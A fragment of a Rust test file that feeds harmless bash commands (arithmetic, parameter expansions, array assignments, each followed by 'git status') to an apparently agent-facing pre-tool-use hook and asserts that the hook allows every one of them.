            "(( x = 1 )) && git status",
            "echo $(( 1 + 2 )) && git status",
            "[[ $# -eq 0 ]] && git status",
            "[[ $? -ne 0 ]] && git status",
            "[[ -v A[0] ]] && git status",
            ": \"${A:0:3}\" && git status",
            ": \"${A:-default}\" && git status",
            ": \"${A[0]}\" && git status",
            ": \"${A[@]}\" && git status",
            "A[0]=1 && git status",
            "let 'x=1' && git status",
            "(( i++ )) && echo hi",
            "shopt -q expand_aliases && git status",
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &ag_commit_payload(&dirty_repo, benign),
                    &[("PATH", &new_path)],
                ))
                .is_none(),
                "benign R20 control must allow: {benign}"
            );
        }
    }
}
